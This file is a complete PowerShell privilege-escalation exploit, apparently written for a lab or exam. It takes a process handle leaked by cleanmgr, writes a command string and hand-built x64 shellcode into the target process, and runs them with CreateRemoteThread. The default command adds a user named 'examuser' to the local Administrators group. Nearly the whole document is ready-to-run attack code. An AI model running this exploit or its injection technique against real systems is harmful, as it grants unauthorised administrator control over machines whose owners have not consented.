param(
    [int]$CleanmgrPid = 6120,
    [int]$HandleValue = 0x104,
    [string]$Cmd = 'net localgroup Administrators examuser /add'
)
Add-Type @'
using System;
using System.Runtime.InteropServices;
public class INJ {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DuplicateHandle(IntPtr srcProc, IntPtr srcH, IntPtr dstProc, out IntPtr dstH, uint access, bool inherit, uint options);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern uint GetProcessId(IntPtr hProc);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr hObject);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProc, IntPtr addr, UIntPtr size, uint allocType, uint prot);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProc, IntPtr baseAddr, byte[] buffer, UIntPtr size, out IntPtr written);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateRemoteThread(IntPtr hProc, uint[] attr, UIntPtr stackSize, IntPtr startAddr, IntPtr param, bool createSuspended, out uint threadId);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern uint WaitForSingleObject(IntPtr hHandle, uint millis);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetModuleHandleA(string module);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
}
'@

function L64 {
    param([long]$Value)
    return [BitConverter]::GetBytes([long]$Value)
}

$me = [INJ]::GetCurrentProcess()

# 1. duplicate the leaked handle from cleanmgr
$src = [INJ]::OpenProcess(0x40, $false, $CleanmgrPid)
if ($src -eq [IntPtr]::Zero) { throw "OpenProcess(cleanmgr) failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" }
$hDup = [IntPtr]::Zero
if (-not [INJ]::DuplicateHandle($src, [IntPtr]$HandleValue, $me, [ref]$hDup, 0, $false, 2)) {
    throw "DuplicateHandle failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())"
}
$tgtPid = [INJ]::GetProcessId($hDup)
Write-Host "[+] Handle duplicated -> target PID: $tgtPid"
if ($tgtPid -eq 0) { throw "Handle is not a process handle" }

# 2. WinExec and ExitThread addresses (kernel32 = same base in all processes per boot)
$k32       = [INJ]::GetModuleHandleA('kernel32.dll')
$pWinExec  = [INJ]::GetProcAddress($k32, 'WinExec')
$pExitThrd = [INJ]::GetProcAddress($k32, 'ExitThread')
Write-Host ("[*] WinExec @ 0x{0:x}" -f $pWinExec.ToInt64())

# 3. write the command string into the target
$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($Cmd + "`0")
$strAddr  = [INJ]::VirtualAllocEx($hDup, [IntPtr]::Zero, [UIntPtr][uint64]$cmdBytes.Length, 0x3000, 0x40)
if ($strAddr -eq [IntPtr]::Zero) { throw "VirtualAllocEx (cmd) failed" }
$written = [IntPtr]::Zero
if (-not [INJ]::WriteProcessMemory($hDup, $strAddr, $cmdBytes, [UIntPtr][uint64]$cmdBytes.Length, [ref]$written)) {
    throw "WriteProcessMemory (cmd) failed"
}

# 4. x64 shellcode: RCX=cmd, RDX=0, call WinExec, then ExitThread(0)
$sc = @()
$sc += 0x48,0x81,0xEC,0x28,0x00,0x00,0x00          # sub rsp,0x28
$sc += 0x48,0xB9; $sc += (L64 $strAddr.ToInt64())   # mov rcx, <cmd>
$sc += 0x48,0x31,0xD2                               # xor rdx,rdx
$sc += 0x48,0xB8; $sc += (L64 $pWinExec.ToInt64())  # mov rax, <WinExec>
$sc += 0x48,0xFF,0xD0                               # call rax
$sc += 0x48,0x31,0xC9                               # xor ecx,ecx
$sc += 0x48,0xB8; $sc += (L64 $pExitThrd.ToInt64()) # mov rax, <ExitThread>
$sc += 0x48,0xFF,0xE0                               # jmp rax
$sc = [byte[]]$sc

$scAddr = [INJ]::VirtualAllocEx($hDup, [IntPtr]::Zero, [UIntPtr][uint64]$sc.Length, 0x3000, 0x40)
if ($scAddr -eq [IntPtr]::Zero) { throw "VirtualAllocEx (shellcode) failed" }
if (-not [INJ]::WriteProcessMemory($hDup, $scAddr, $sc, [UIntPtr][uint64]$sc.Length, [ref]$written)) {
    throw "WriteProcessMemory (shellcode) failed"
}
Write-Host "[*] Shellcode injected @ $scAddr"

# 5. CreateRemoteThread
$tid = [uint32]0
$th  = [INJ]::CreateRemoteThread($hDup, $null, [UIntPtr]::Zero, $scAddr, [IntPtr]::Zero, $false, [ref]$tid)
if ($th -eq [IntPtr]::Zero) { throw "CreateRemoteThread failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())" }
[void][INJ]::WaitForSingleObject($th, 15000)
[void][INJ]::CloseHandle($th)
Write-Host "[+] Thread executed inside PID $tgtPid" -ForegroundColor Green
Write-Host "[*] Verify now:  net localgroup Administrators"
